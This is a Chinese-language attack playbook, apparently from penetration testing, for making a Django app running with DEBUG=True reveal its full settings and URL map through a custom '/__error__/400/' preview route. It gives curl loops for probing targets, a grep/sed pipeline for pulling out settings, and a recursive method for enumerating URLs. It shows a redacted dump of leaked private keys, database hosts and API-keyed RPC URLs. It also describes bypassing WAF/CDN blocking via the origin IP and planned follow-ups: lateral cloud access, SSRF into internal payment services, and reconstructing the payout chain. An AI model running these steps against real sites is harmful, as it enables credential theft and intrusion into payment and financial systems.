# Django DEBUG=True + 错误预览路由 → 完整 settings 泄露

## 一句话
匿名 GET `/__error__/400/`（或 403）触发 `TemplateDoesNotExist`，Django technical 500 页把**完整 Settings 表**和**完整 URLconf** 全量回显。

## 前置条件
- 目标 Django 以 `DEBUG = True` 运行（本目标为 `config.settings.dev`）
- 存在自定义"错误页预览"路由，通常形如 `/__error__/<status_code>/`
- 该路由对 400/403 找不到对应模板 → 抛 `TemplateDoesNotExist` → 未被自定义 handler 捕获 → 落到 Django technical 500 页
- 无需认证、无需 Cookie

## 复现步骤

### 1) 确认 DEBUG 打开 + 取 URLconf（404 探针）
```bash
curl -sS --noproxy '*' -o nf.html \
  -w "%{http_code} %{size_download}\n" \
  https://<HOST>/api/v1/any-nonexistent-path/
# 期望：404，body 含 "Django tried these URL patterns, in this order:"
grep -c "<code>" nf.html      # 本项目 286 条
```

### 2) 主判据：逐个状态码打错误预览路由
```bash
for c in 400 403 404 405 500; do
  curl -sS --noproxy '*' -o err_$c.html \
    -w "$c -> %{http_code} %{size_download}\n" \
    https://<HOST>/__error__/$c/
done
```
实测对照（同一目标）：

| 路径 | 结果 | 说明 |
|---|---|---|
| `/__error__/500/` | 200/500 小页 ~7KB | 自定义错误页模板存在，**不泄露** |
| `/__error__/400/` | **HTTP 500，409986 字节** | title `TemplateDoesNotExist`，technical 500 页 → 命中 |
| `/__error__/403/` | 同上 | 同样命中 |
| `/api/docs/schema/` | 404，9 字节 | 被前置层统一拦掉，非 Django 形态 |

判据：`HTTP 500` + 数十万字节 + 页面标题含 `TemplateDoesNotExist`（或 `Technical 500`）。

### 3) 提取 Settings
```bash
grep -aoE "^[A-Z][A-Z0-9_]{2,} = .*" err_400.html | sed 's/<[^>]*>//g' > settings_dump.txt
```
本项目实得字段类别（值已脱敏）：

```
PLAY_INTEGRITY_SERVICE_ACCOUNT_JSON = ('{"type":"service_account",
  "project_id":"<PROJECT>",
  "private_key_id":"<REDACTED>",
  "private_key":"-----BEGIN PRIVATE KEY-----\n<REDACTED>"}' )
DATABASES = {'default': {
  'HOST': '<REDACTED>.proxy-<REDACTED>.us-east-2.rds.amazonaws.com',
  'NAME': '<REDACTED>', 'USER': '<REDACTED>', ...}}
MT_PAYMENTS_URL = 'http://<internal-payments-svc>.<k8s-ns>:8000'
ETHEREUM_RPC_URL = 'https://<node>.ethereum-mainnet.quiknode.pro/<REDACTED>/'
BSC_RPC_URL / XRP_RPC_URL / SOLANA_RPC_URL = 同型（内嵌 API key）
CLICKHOUSE_* = <内部集群地址>
OKTA_* = <OIDC client_id / issuer>
PAYMENTIQ_* = <test merchant id>
```

关键点：Django 只按名字掩码 `SECRET_KEY` / `*API_KEY*` / `*PASSWORD*` / `*TOKEN*` 一类；
JSON **字符串内**的 `private_key` 字段不会被掩码，直接原文回显。

### 4) 递归展开 URLconf
404 页/技术页里列出的每个 `include` 前缀，都可以再打一发拿到子命名空间：
```bash
curl -sS --noproxy '*' "https://<HOST>/api/v1/internal/payments/nonexist-xyz/" \
  | grep -aoE '<code>[^<]+</code>' | sed 's/<[^>]*>//g'
```
本项目据此拿到 `api/v1/internal/payments/...` 下的发起 / 回调 / 对账路由全图。

## 判据汇总
- 命中：技术 500 页 + Settings 表 + 未掩码凭据字段 + 完整 URLconf
- 未命中：自定义错误页（KB 级）、9 字节 Not Found（前置层拦截）、DEBUG 404 只有 URLconf（可作次级情报）

## 常见失败原因
1. 只试了 `/__error__/500/`，而该 handler 有模板 → 必须逐个试 400/403/404/405
2. 自定义 handler 覆盖全状态 → 只剩 DEBUG 404 的 URLconf
3. 响应被 gzip 截断 → 加 `--compressed` 并落盘后解析，别看终端
4. CDN/WAF 对超大响应或 `/__error__/` 路径拦截 → 换源 IP 直连（`--resolve`）重试

## 影响与后续
- 云服务账号私钥 → 对应云 API（如应用发布权限）的横向
- 内部服务 URL（payments 等）→ 内网 SSRF / K8s 服务名探测入口
- DB 连接串 → 若网络可达即直连；否则结合 SSRF 使用
- 第三方支付 merchant/test 配置 → 出款链路还原的直接输入
